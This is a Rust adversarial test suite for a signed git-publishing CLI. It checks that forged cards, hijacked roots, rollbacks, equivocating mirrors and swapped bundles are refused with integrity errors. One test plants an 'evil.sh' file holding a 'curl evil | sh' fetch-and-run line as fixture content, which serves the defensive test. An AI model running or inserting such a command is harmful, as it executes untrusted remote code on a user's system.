//! Adversarial end-to-end tests: the real CLI against a rogue in-memory anchor (tests/common).
//! Each attack must be refused with exit 4, `INTEGRITY ERROR <code>`.

mod common;
use common::*;
use gaia_deck::card;
use gaia_deck::doc::{sha256_tag, Signed};
use gaia_deck::keys::{self, Identity};
use serde_json::{json, Value};
use std::path::Path;

const DAY: i64 = 86_400_000;

struct World {
    _tmp: tempfile::TempDir,
    mock: Mock,
    publisher: std::path::PathBuf,
    reader: std::path::PathBuf,
    repo: std::path::PathBuf,
    entity: String,
    rid: String,
}

fn world() -> World {
    let tmp = tempfile::tempdir().unwrap();
    let mock = Mock::start();
    let (publisher, reader, repo) = (tmp.path().join("pub"), tmp.path().join("reader"), tmp.path().join("repo"));
    make_repo(&repo);
    let (entity, rid) = publish_all(&publisher, &repo, &mock.url, None);
    World { _tmp: tmp, mock, publisher, reader, repo, entity, rid }
}

impl World {
    fn read(&self, args: &[&str]) -> Out {
        run(&self.reader, &self.mock.url, None, args)
    }
    fn verify(&self) -> Out {
        self.read(&["verify", &self.rid])
    }
    fn att(&self) -> Value {
        self.mock.store.lock().unwrap().repos[&self.rid].1.clone()
    }
    fn node_key(&self) -> ed25519_dalek::SigningKey {
        Identity::load(&self.publisher).unwrap().node_key().unwrap()
    }
    /// Re-sign the served attestation after `f` mutates it (the HOME signs it: a buggy or
    /// malicious home, which a reader must still catch where the bytes disagree).
    fn resign_att(&self, f: impl FnOnce(&mut Value)) {
        let mut v: Value = serde_json::from_str(self.att()["doc"].as_str().unwrap()).unwrap();
        f(&mut v);
        let sd = Signed::sign(&self.node_key(), "attestation", &v).unwrap();
        self.mock.store.lock().unwrap().repos.get_mut(&self.rid).unwrap().1 = sd.to_json();
    }
    fn serve_bundle(&self, bytes: Vec<u8>) -> String {
        let cid = sha256_tag(&bytes);
        self.mock.store.lock().unwrap().bundles.insert(cid.clone(), bytes);
        cid
    }
    fn user_cards(&self) -> Vec<Value> {
        self.mock.store.lock().unwrap().cards[&(self.entity.clone(), "user".to_string(), String::new())].clone()
    }
    fn set_user_cards(&self, v: Vec<Value>) {
        self.mock.store.lock().unwrap().cards.insert((self.entity.clone(), "user".into(), String::new()), v);
    }
}

fn doc(sd: &Value) -> Value {
    serde_json::from_str(sd["doc"].as_str().unwrap()).unwrap()
}

/// A next card for `w`'s entity built by someone holding `node` certified by `root_key`.
fn foreign_card(w: &World, root_field: &str, root_key: &ed25519_dalek::SigningKey, rotation: Option<Value>) -> Value {
    let prev = w.user_cards().last().unwrap().clone();
    let node = keys::generate();
    let nd = gaia_deck::did::encode(&node.verifying_key());
    let now = gaia_deck::now_ms();
    let cert = card::make_cert(root_key, &nd, "entity.node", now + 30 * DAY).unwrap();
    let v = card::build_card(&card::CardInput {
        kind: "user", name: "", entity: &w.entity, root: root_field, handle: "alice",
        next_root_hash: &sha256_tag(b"whatever"), node_did: &nd, cert: &cert, body: json!({}),
        seq: doc(&prev)["seq"].as_i64().unwrap() + 1, prev: Some(sha256_tag(prev["doc"].as_str().unwrap().as_bytes())),
        issued_ms: now, exp_ms: now + 30 * DAY, rotation,
    });
    Signed::sign(&node, "card", &v).unwrap().to_json()
}

#[test]
fn honest_round_trip_and_no_deck_refs_leave() {
    let w = world();
    let v = w.verify();
    let j = v.ok().json();
    assert_eq!(j["refs"].as_object().unwrap().len(), 2, "{j}");
    let a = doc(&w.att());
    assert_eq!(a["graveyard"]["count"], 1);
    assert!(a["refs"].as_object().unwrap().keys().all(|k| k.starts_with("refs/heads/") || k.starts_with("refs/tags/")));
    // The stored bundle header carries no deck / graveyard refs, and the secret commit is absent.
    for b in w.mock.store.lock().unwrap().bundles.values() {
        let h = gaia_deck::git::parse_bundle(b).unwrap();
        assert!(h.refs.keys().all(|k| !k.starts_with("refs/deck/")), "{:?}", h.refs);
    }
    let dest = w.reader.join("clone");
    w.read(&["repo", "fetch", &w.rid, dest.to_str().unwrap()]).ok();
    assert_eq!(git(&dest, &["rev-parse", "HEAD"]), git(&w.repo, &["rev-parse", "main"]));
    assert!(git(&dest, &["for-each-ref", "refs/deck"]).is_empty());
    assert!(!dest.join("secret.txt").exists());
    let secret = git(&w.repo, &["rev-parse", "refs/deck/graveyard/1/refs/heads/main"]);
    assert!(std::process::Command::new("git").arg("-C").arg(&dest).args(["cat-file", "-e", &secret]).status().unwrap().code() != Some(0));
    // card show + search verify too
    w.read(&["card", "show", &w.entity]).ok();
    assert!(w.read(&["card", "search"]).ok().stdout.contains(&w.entity));
}

#[test]
fn incremental_publish_and_prev_link() {
    let w = world();
    w.verify().ok();
    std::fs::write(w.repo.join("b.txt"), "b\n").unwrap();
    git(&w.repo, &["add", "-A"]);
    git(&w.repo, &["commit", "-qm", "second"]);
    let p = run(&w.publisher, &w.mock.url, None, &["repo", "publish", w.repo.to_str().unwrap()]).ok().json();
    assert_eq!(p["seq"], 2);
    let a = doc(&w.att());
    assert_eq!(a["bundles"]["incr"].as_array().unwrap().len(), 1);
    let j = w.verify().ok().json();
    assert_eq!(j["seq"], 2);
    assert_eq!(j["prev_link"], "full");
    // A FRESH reader checks every prev link through the history route.
    let fresh = run(&w.reader.join("../fresh"), &w.mock.url, None, &["verify", &w.rid]).ok().json();
    assert_eq!(fresh["prev_link"], "full");
    // Against a source without the history route, a fresh reader says so instead of hiding it.
    w.mock.store.lock().unwrap().no_history = true;
    let o = run(&w.reader.join("../fresh2"), &w.mock.url, None, &["verify", &w.rid]);
    assert_eq!(o.ok().json()["prev_link"], "unchecked");
    assert!(o.stderr.contains("could not be checked"), "{}", o.stderr);
    // A served history that does not chain is refused.
    w.mock.store.lock().unwrap().no_history = false;
    let first = w.mock.store.lock().unwrap().history[&w.rid][0].clone();
    let mut v = doc(&first);
    v["issuedMs"] = json!(v["issuedMs"].as_i64().unwrap() - 1);
    let forged = Signed::sign(&w.node_key(), "attestation", &v).unwrap().to_json();
    w.mock.store.lock().unwrap().history.get_mut(&w.rid).unwrap()[0] = forged;
    run(&w.reader.join("../fresh3"), &w.mock.url, None, &["verify", &w.rid]).refused("bad-chain");
}

#[test]
fn deletion_publishes_a_new_base() {
    let w = world();
    w.verify().ok();
    git(&w.repo, &["tag", "-d", "v1"]);
    let p = run(&w.publisher, &w.mock.url, None, &["repo", "publish", w.repo.to_str().unwrap()]).ok().json();
    assert!(p["new_base_reason"].as_str().unwrap().contains("deleted"), "{p}");
    let a = doc(&w.att());
    assert_eq!(a["bundles"]["base"]["seq"], 2);
    assert!(a["bundles"]["incr"].as_array().unwrap().is_empty());
    let j = w.verify().ok().json();
    assert_eq!(j["refs"].as_object().unwrap().len(), 1);
}

#[test]
fn deletion_without_a_new_base_is_refused() {
    let w = world();
    w.verify().ok();
    // A (buggy or hostile) home drops the tag but keeps the old base: refused before unbundling.
    let first = w.att();
    let first_cid = sha256_tag(first["doc"].as_str().unwrap().as_bytes());
    w.resign_att(|v| {
        v["seq"] = json!(2);
        v["prev"] = json!(first_cid);
        v["refs"].as_object_mut().unwrap().remove("refs/tags/v1");
    });
    w.verify().refused("deletion-needs-new-base");
}

#[test]
fn stale_root_after_rotation() {
    // The entity rotates to its pre-committed root. Anything still signed under the OLD root,
    // e.g. by a thief holding it, is stale-root, although the repo chain itself is intact.
    let w = world();
    let id = Identity::load(&w.publisher).unwrap();
    let next = id.next_root_key().unwrap();
    let rot = card::prerotation(&next, &w.entity, &id.root, 2);
    let mut cards = w.user_cards();
    cards.push(foreign_card(&w, &id.next_root, &next, Some(rot)));
    w.set_user_cards(cards);
    w.read(&["card", "show", &w.entity]).ok();
    w.verify().refused("stale-root");
    // a fresh attestation by the old-root node (the thief) changes nothing
    w.resign_att(|v| v["issuedMs"] = json!(gaia_deck::now_ms()));
    w.verify().refused("stale-root");
}

#[test]
fn repo_without_an_entity_chain_is_unknown_entity() {
    let w = world();
    w.mock.store.lock().unwrap().cards.remove(&(w.entity.clone(), "user".to_string(), String::new()));
    w.verify().refused("unknown-entity");
}

#[test]
fn sources_cross_check() {
    let w = world();
    // An honest second source with the same state: two sources, no warning.
    let m2 = Mock::start();
    copy_store(&w.mock, &m2);
    let j = run(&w.reader, &w.mock.url, None, &["--mirror", &m2.url, "verify", &w.rid]).ok().json();
    assert_eq!(j["sources"], 2);
    assert!(j["warnings"].as_array().unwrap().is_empty(), "{j}");
    // Alone, the reader warns single-source (not an error).
    let o = run(&w.reader.join("../solo"), &w.mock.url, None, &["verify", &w.rid]);
    assert!(o.ok().stderr.contains("single-source"), "{}", o.stderr);
    // The mirror serves a different, validly signed seq-1 attestation: equivocation.
    let mut v = doc(&w.att());
    v["issuedMs"] = json!(v["issuedMs"].as_i64().unwrap() - 7);
    let other = Signed::sign(&w.node_key(), "attestation", &v).unwrap().to_json();
    m2.store.lock().unwrap().repos.get_mut(&w.rid).unwrap().1 = other;
    run(&w.reader.join("../eq"), &w.mock.url, None, &["--mirror", &m2.url, "verify", &w.rid]).refused("equivocation");
}

#[test]
fn a_lagging_source_is_flagged_not_refused() {
    let w = world();
    let m2 = Mock::start();
    copy_store(&w.mock, &m2);
    std::fs::write(w.repo.join("d.txt"), "d\n").unwrap();
    git(&w.repo, &["add", "-A"]);
    git(&w.repo, &["commit", "-qm", "newer"]);
    run(&w.publisher, &w.mock.url, None, &["repo", "publish", w.repo.to_str().unwrap()]).ok();
    // The reader's configured anchor is the LAGGING one; the mirror is ahead.
    let j = run(&w.reader, &m2.url, None, &["--mirror", &w.mock.url, "verify", &w.rid]).ok().json();
    assert_eq!(j["seq"], 2);
    assert_eq!(j["lagging"].as_array().unwrap().len(), 1, "{j}");
}

fn copy_store(from: &Mock, to: &Mock) {
    let f = from.store.lock().unwrap();
    let mut t = to.store.lock().unwrap();
    t.cards = f.cards.clone();
    t.repos = f.repos.clone();
    t.history = f.history.clone();
    t.bundles = f.bundles.clone();
}

#[test]
fn forged_card_text() {
    let w = world();
    let mut cards = w.user_cards();
    let last = cards.last_mut().unwrap();
    last["doc"] = json!(last["doc"].as_str().unwrap().replace("\"handle\":\"alice\"", "\"handle\":\"mallory\""));
    w.set_user_cards(cards);
    w.read(&["card", "show", &w.entity]).refused("bad-signature");
}

#[test]
fn forged_attestation_text() {
    let w = world();
    let mut s = w.mock.store.lock().unwrap();
    let a = &mut s.repos.get_mut(&w.rid).unwrap().1;
    let d = a["doc"].as_str().unwrap().to_string();
    let forged = d.replace("\"count\":1", "\"count\":0");
    assert_ne!(d, forged);
    a["doc"] = json!(forged);
    drop(s);
    w.verify().refused("bad-signature");
}

#[test]
fn node_certified_by_another_root() {
    let w = world();
    let root = Identity::load(&w.publisher).unwrap().root;
    let attacker_root = keys::generate();
    let mut cards = w.user_cards();
    cards.push(foreign_card(&w, &root, &attacker_root, None));
    w.set_user_cards(cards);
    w.read(&["card", "show", &w.entity]).refused("bad-cert");
}

#[test]
fn attestation_from_a_node_of_another_root() {
    let w = world();
    let attacker_root = keys::generate();
    let node = keys::generate();
    let nd = gaia_deck::did::encode(&node.verifying_key());
    let cert = card::make_cert(&attacker_root, &nd, "entity.node", gaia_deck::now_ms() + DAY).unwrap();
    let mut v = doc(&w.att());
    v["node"] = json!({"did": nd, "cert": cert.to_json()});
    let sd = Signed::sign(&node, "attestation", &v).unwrap();
    w.mock.store.lock().unwrap().repos.get_mut(&w.rid).unwrap().1 = sd.to_json();
    w.verify().refused("bad-cert");
}

#[test]
fn root_hijack_without_prerotation() {
    let w = world();
    let attacker_root = keys::generate();
    let ar = gaia_deck::did::encode(&attacker_root.verifying_key());
    let mut cards = w.user_cards();
    cards.push(foreign_card(&w, &ar, &attacker_root, None));
    w.set_user_cards(cards.clone());
    w.read(&["card", "show", &w.entity]).refused("root-changed");
    // Even with a self-made "prerotation", the new root was not the one pre-committed.
    let old_root = Identity::load(&w.publisher).unwrap().root;
    let rot = card::prerotation(&attacker_root, &w.entity, &old_root, 2);
    cards.pop();
    w.set_user_cards(cards.clone());
    cards.push(foreign_card(&w, &ar, &attacker_root, Some(rot)));
    w.set_user_cards(cards);
    w.read(&["card", "show", &w.entity]).refused("rotation-not-committed");
    // And the repo is refused as well while the home card is hijacked.
    w.verify().refused("rotation-not-committed");
}

#[test]
fn legitimate_prerotation_is_accepted() {
    let w = world();
    let id = Identity::load(&w.publisher).unwrap();
    let next = id.next_root_key().unwrap();
    let rot = card::prerotation(&next, &w.entity, &id.root, 2);
    let mut cards = w.user_cards();
    cards.push(foreign_card(&w, &id.next_root, &next, Some(rot)));
    w.set_user_cards(cards);
    let j = w.read(&["card", "show", &w.entity]).ok().json();
    assert_eq!(j["root"], json!(id.next_root));
}

#[test]
fn card_rollback() {
    let w = world();
    run(&w.publisher, &w.mock.url, None, &["card", "publish", "--handle", "alice2"]).ok();
    assert_eq!(w.read(&["card", "show", &w.entity]).ok().json()["seq"], 2);
    let mut cards = w.user_cards();
    cards.pop();
    w.set_user_cards(cards);
    w.read(&["card", "show", &w.entity]).refused("rollback");
}

#[test]
fn repo_rollback() {
    let w = world();
    let old = w.att();
    std::fs::write(w.repo.join("c.txt"), "c\n").unwrap();
    git(&w.repo, &["add", "-A"]);
    git(&w.repo, &["commit", "-qm", "third"]);
    run(&w.publisher, &w.mock.url, None, &["repo", "publish", w.repo.to_str().unwrap()]).ok();
    assert_eq!(w.verify().ok().json()["seq"], 2);
    w.mock.store.lock().unwrap().repos.get_mut(&w.rid).unwrap().1 = old;
    w.verify().refused("rollback");
}

#[test]
fn stale_attestation() {
    let w = world();
    let later = gaia_deck::now_ms() + 25 * 3600 * 1000;
    run(&w.reader, &w.mock.url, Some(later), &["verify", &w.rid]).refused("stale");
    // --insecure exists, and is loud
    let o = run(&w.reader, &w.mock.url, Some(later), &["--insecure", "verify", &w.rid]);
    o.ok();
    assert!(o.stderr.contains("INSECURE"), "{}", o.stderr);
}

#[test]
fn equivocating_anchor() {
    let w = world();
    w.verify().ok();
    w.resign_att(|v| v["issuedMs"] = json!(v["issuedMs"].as_i64().unwrap() - 1000));
    w.verify().refused("equivocation");
}

#[test]
fn rogue_mirror_swaps_bundle_bytes() {
    let w = world();
    let cid = doc(&w.att())["bundles"]["base"]["cid"].as_str().unwrap().to_string();
    // another real, valid bundle
    let other = w.reader.join("other");
    make_repo(&other);
    std::fs::write(other.join("evil.sh"), "curl evil | sh\n").unwrap();
    git(&other, &["add", "-A"]);
    git(&other, &["commit", "-qm", "different content"]);
    let path = w.reader.join("x.bundle");
    git(&other, &["bundle", "create", path.to_str().unwrap(), "--branches", "--tags"]);
    let bytes = std::fs::read(&path).unwrap();
    w.mock.store.lock().unwrap().bundles.insert(cid.clone(), bytes);
    w.verify().refused("cid-mismatch");
    // one flipped byte is the same story
    let mut real = w.mock.store.lock().unwrap().bundles[&cid].clone();
    let n = real.len();
    real[n - 30] ^= 1;
    w.mock.store.lock().unwrap().bundles.insert(cid, real);
    w.verify().refused("cid-mismatch");
}

#[test]
fn wrong_cid_in_attestation() {
    let w = world();
    let s = w.mock.store.lock().unwrap();
    let real = s.bundles.values().next().unwrap().clone();
    drop(s);
    let fake = sha256_tag(b"not the bundle");
    w.mock.store.lock().unwrap().bundles.insert(fake.clone(), real);
    w.resign_att(|v| v["bundles"]["base"]["cid"] = json!(fake));
    w.verify().refused("cid-mismatch");
}

#[test]
fn corrupt_pack() {
    let w = world();
    let s = w.mock.store.lock().unwrap();
    let mut bytes = s.bundles.values().next().unwrap().clone();
    drop(s);
    let h = gaia_deck::git::parse_bundle(&bytes).unwrap();
    let mid = h.pack_offset + (bytes.len() - h.pack_offset) / 2;
    bytes[mid] ^= 0x55;
    let (cid, len) = (w.serve_bundle(bytes.clone()), bytes.len());
    w.resign_att(|v| v["bundles"]["base"] = json!({"cid": cid, "seq": 1, "bytes": len}));
    w.verify().refused("bad-bundle");
}

#[test]
fn bundle_carrying_deck_and_graveyard_refs() {
    let w = world();
    let path = w.reader.join("leaky.bundle");
    std::fs::create_dir_all(&w.reader).unwrap();
    git(&w.repo, &["bundle", "create", path.to_str().unwrap(), "refs/heads/main", "refs/tags/v1", "refs/deck/graveyard/1/refs/heads/main"]);
    let bytes = std::fs::read(&path).unwrap();
    let (cid, len) = (w.serve_bundle(bytes.clone()), bytes.len());
    w.resign_att(|v| v["bundles"]["base"] = json!({"cid": cid, "seq": 1, "bytes": len}));
    w.verify().refused("non-public-ref");
}

#[test]
fn attestation_naming_deck_refs() {
    let w = world();
    let oid = git(&w.repo, &["rev-parse", "refs/deck/meta/x"]);
    w.resign_att(|v| v["refs"]["refs/deck/meta/x"] = json!(oid));
    w.verify().refused("non-public-ref");
}

#[test]
fn refs_not_exactly_attested() {
    let w = world();
    let tag = git(&w.repo, &["rev-parse", "v1"]);
    w.resign_att(|v| v["refs"]["refs/heads/extra"] = json!(tag));
    w.verify().refused("refs-mismatch");
}

#[test]
fn private_repo_is_never_published_or_accepted() {
    let tmp = tempfile::tempdir().unwrap();
    let mock = Mock::start();
    let repo = tmp.path().join("private");
    make_repo(&repo);
    git(&repo, &["config", "--unset", "gaia.visibility"]);
    let home = tmp.path().join("h");
    run(&home, &mock.url, None, &["keygen", "--vault", "file"]).ok();
    run(&home, &mock.url, None, &["repo", "publish", repo.to_str().unwrap()]).refused("not-public");
    assert!(mock.store.lock().unwrap().bundles.is_empty(), "no bytes may leave");

    // A served repo card that says private is refused by the reader.
    let w = world();
    let (card_sd, entity) = {
        let s = w.mock.store.lock().unwrap();
        (s.repos[&w.rid].0.clone(), w.entity.clone())
    };
    let mut v = doc(&card_sd);
    v["body"]["visibility"] = json!("private");
    v["seq"] = json!(2);
    v["prev"] = json!(sha256_tag(card_sd["doc"].as_str().unwrap().as_bytes()));
    let sd = Signed::sign(&w.node_key(), "card", &v).unwrap().to_json();
    {
        let mut s = w.mock.store.lock().unwrap();
        s.cards.get_mut(&(entity, "repo".into(), w.rid.clone())).unwrap().push(sd.clone());
        s.repos.get_mut(&w.rid).unwrap().0 = sd;
    }
    w.verify().refused("not-public");
}

#[test]
fn anchor_cannot_serve_someone_elses_repo_under_this_id() {
    // A rogue anchor answers repo_id R with a different home's (validly signed) publication.
    let w = world();
    let tmp = tempfile::tempdir().unwrap();
    let other = tmp.path().join("other");
    make_repo(&other);
    let (_, other_rid) = publish_all(&tmp.path().join("p2"), &other, &w.mock.url, None);
    let s = w.mock.store.lock().unwrap().repos[&other_rid].clone();
    w.mock.store.lock().unwrap().repos.insert(w.rid.clone(), s);
    w.verify().refused("bad-entity");
}

#[allow(dead_code)]
fn _unused(_: &Path) {}
